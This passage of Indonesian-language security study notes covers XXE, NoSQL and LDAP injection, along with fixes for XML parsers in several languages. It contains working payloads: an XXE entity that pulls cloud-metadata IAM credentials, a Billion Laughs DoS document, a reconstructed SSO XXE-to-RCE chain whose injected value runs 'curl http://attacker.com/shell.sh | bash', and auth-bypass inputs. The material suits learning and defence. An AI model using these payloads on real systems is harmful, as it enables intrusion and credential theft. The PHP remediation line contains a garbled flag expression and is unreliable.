  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<data>&xxe;</data>
```

XXE bisa dipakai murni sebagai **SSRF primitive** — `SYSTEM` identifier
tidak harus `file://`, bisa `http://` ke internal network atau cloud
metadata (lihat `A10-ssrf.md` §5 untuk detail eksploitasi metadata
per-provider).

### 3.5 Billion Laughs / XML Entity Expansion (Denial of Service)

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!-- ... berlanjut sampai lol9, tiap level melipatgandakan 10x -->
]>
<lolz>&lol9;</lolz>
```

Entity yang saling mereferensikan membuat parser mencoba expand jadi
**miliaran karakter** dari payload yang cuma beberapa KB — memory
exhaustion, DoS murni tanpa perlu baca file apa pun.

## 4. Studi Kasus & PoC — Rekonstruksi Chaining XXE → Command Injection (Ilustratif)

> Skenario ini direkonstruksi dari deskripsi publik singkat sebuah
> temuan YesWeHack (CVSS 10.0, unauthenticated RCE) — detail payload
> exact tidak dipublikasikan peneliti aslinya, jadi PoC di bawah adalah
> **rekonstruksi teknis yang masuk akal** berdasarkan pola yang
> dijelaskan ("parser XML salah konfigurasi" → "baca config internal"
> → "shell command tidak di-escape"), bukan reproduksi payload asli.

**Tahap 1 — XXE di endpoint SSO unauthenticated:**

```http
POST /sso/saml/acs HTTP/1.1
Host: target.tld
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///opt/app/config/internal-services.xml">
]>
<samlp:Response>&xxe;</samlp:Response>

HTTP/1.1 400 Bad Request
{"error": "SAML parsing failed: <internal-services><service name=\"report-generator\" host=\"10.0.5.12\" binary=\"/opt/tools/convert\"/></internal-services>"}
```

Isi file config (path binary internal, hostname service lain) bocor
lewat error message parsing yang tidak disaring.

**Tahap 2 — Command injection di fitur yang memakai parameter dari config ini:**

Fitur lain (misal "regenerate report"/"sync service") yang membangun
command shell memakai `host`/`binary` dari config yang sama:

```javascript
// Pola root cause (lihat A03 §Bagian II)
exec(`${binaryPath} --target ${serviceHost} --mode sync`);
```

Kalau `serviceHost` ternyata bisa dipengaruhi (lewat endpoint config
lain yang juga tidak divalidasi, atau karena value yang sama dipakai
di query parameter publik), attacker menyisipkan payload command
injection ke dalamnya:

```http
POST /sync-service HTTP/1.1
Host: target.tld
Content-Type: application/json

{"host": "10.0.5.12; curl http://attacker.com/shell.sh | bash;"}

HTTP/1.1 200 OK
```

**Hasil akhir**: RCE penuh, **tanpa autentikasi** — attacker tidak
pernah perlu login, karena titik masuk pertama (XXE) ada di endpoint
SSO yang secara desain harus unauthenticated.

**Chaining lesson (kenapa CVSS 10.0 masuk akal)**: unauthenticated +
network-exploitable + impact RCE penuh = skor tertinggi di CVSS. Dua
bug "sedang" (XXE info-disclosure + command injection yang butuh
parameter spesifik) saling melengkapi jadi critical murni lewat
chaining, bukan karena salah satu bug itu sendiri sudah critical.

## 5. Remediasi & Mitigasi Teknis

**Patched (Java):**

```java
DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true); // blok DTD total
factory.setXIncludeAware(false);
factory.setExpandEntityReferences(false);
DocumentBuilder builder = factory.newDocumentBuilder();
```

**Patched (PHP ≥ 8.0, entity loader sudah disabled by default; untuk versi lama):**

```php
<?php
libxml_set_external_entity_loader(null); // blok entity loader eksternal
$xml = simplexml_load_string($userInput, 'SimpleXMLElement', LIBXML_NOENT | LIBXML_DTDLOAD ? 0 : 0);
```

**Patched (Python — `lxml`):**

```python
from lxml import etree
parser = etree.XMLParser(resolve_entities=False, no_network=True, dtd_validation=False)
tree = etree.parse(user_xml_file, parser)
```

**Patched (.NET):**

```csharp
XmlReaderSettings settings = new XmlReaderSettings();
settings.DtdProcessing = DtdProcessing.Prohibit; // blok DTD total
XmlReader reader = XmlReader.Create(userSuppliedXmlStream, settings);
```

| Lapisan | Mitigasi |
|---|---|
| Aplikasi | **Nonaktifkan DTD eksternal & external entity resolution** di level konfigurasi parser — ini satu-satunya mitigasi yang benar-benar menutup XXE, bukan sanitasi input (sintaks DTD terlalu fleksibel untuk di-blocklist string) |
| Dependency | Update library parser XML ke versi yang sudah secure-by-default (banyak bahasa modern sudah menonaktifkan DTD eksternal di versi terbaru) — lihat `A06-vulnerable-components.md` |
| Desain | Kalau memungkinkan, ganti format input dari XML ke JSON untuk endpoint baru (JSON secara desain tidak punya konsep DTD/external entity) |
| Defense-in-depth | Jalankan proses parsing XML di sandbox/container terisolasi dengan akses filesystem & network minimal — kalau XXE tetap lolos karena kelalaian konfigurasi, dampaknya dibatasi |

---

# BAGIAN V — NoSQL Injection & LDAP Injection (Ringkas)

## NoSQL Injection (MongoDB)

**Kode rentan (Node.js + MongoDB native driver):**

```javascript
app.post('/login', (req, res) => {
  db.collection('users').findOne({
    username: req.body.username,
    password: req.body.password  // VULNERABLE — operator MongoDB bisa diselipkan di body JSON
  }, (err, user) => { /* ... */ });
});
```

**Payload (body JSON, bukan query string):**

```json
{"username": "admin", "password": {"$ne": null}}
```

Operator `$ne` (not equal) membuat kondisi password selalu benar untuk
nilai apapun yang bukan `null` — auth bypass tanpa tahu password sama
sekali.

**Remediasi**: validasi tipe data input ketat (reject object di field
yang seharusnya string), pakai library sanitasi (`mongo-sanitize`) yang
strip operator `$` dari input sebelum masuk query.

## LDAP Injection

**Kode rentan (Java):**

```java
String filter = "(&(uid=" + username + ")(password=" + password + "))";
NamingEnumeration results = ctx.search(base, filter, controls); // VULNERABLE
```

**Payload auth bypass:**

```
username: admin)(&(password=*)
```

**Remediasi**: escape karakter spesial LDAP (`(`, `)`, `*`, `\`, NUL)
sebelum masuk filter, atau pakai parameterized LDAP query API kalau
library mendukung.

---

## Referensi Internal

| Sumber | Fungsi |
|---|---|
| `AGENTS.md` §9 | Trigger playbook RCE (`_playbooks/rce.md`) — mencakup SQLi/command-injection/SSTI/deserialization |
| `_catatan-belajar/celah-kritis-dan-sinyal-arsitektur.md` §1, §5 | Ranking bahaya RCE-class + sinyal arsitektur (file processing, legacy app) |
| memory `recon-flag-rce-feature-signals` | Daftar fitur yang wajib diflag proaktif saat recon (ping/convert/backup/webhook) |
| `_catatan-belajar/owasp-top10/A10-ssrf.md` §5 | XXE → SSRF (Bagian IV §3.4) — eksploitasi cloud metadata lanjutan |
| `_catatan-belajar/owasp-top10/A06-vulnerable-components.md` | Root cause XXE sering berasal dari library parser XML versi lama |
| `~/go/bin/interactsh-client` | OOB listener untuk blind XXE (Bagian IV §3.3) |
| `~/tools/SSTImap/`, `commix`, `sqlmap` | Tool lokal untuk screening (lihat AGENTS.md §8) |
